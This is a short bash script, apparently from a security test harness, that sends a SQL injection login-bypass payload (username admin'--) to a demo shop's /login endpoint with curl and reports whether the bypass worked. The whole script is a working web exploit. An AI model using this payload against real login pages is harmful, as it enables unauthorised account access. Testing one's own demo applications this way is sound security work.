#!/usr/bin/env bash
# SQL injection login bypass against the demo shop (username: admin'--).
set -uo pipefail
. "$(dirname "$0")/_common.sh"
parse_target "$@"

out=$(curl -s -m 10 -w '\n%{http_code}' --data-urlencode "username=admin'--" --data-urlencode "password=x" "$TARGET/login")
code=$(printf '%s' "$out" | tail -n1)
body=$(printf '%s' "$out" | sed '$d')
worked=no; printf '%s' "$body" | grep -q '"ok":true' && worked=yes
echo "sqli_login      $(classify "$code" "$worked")"
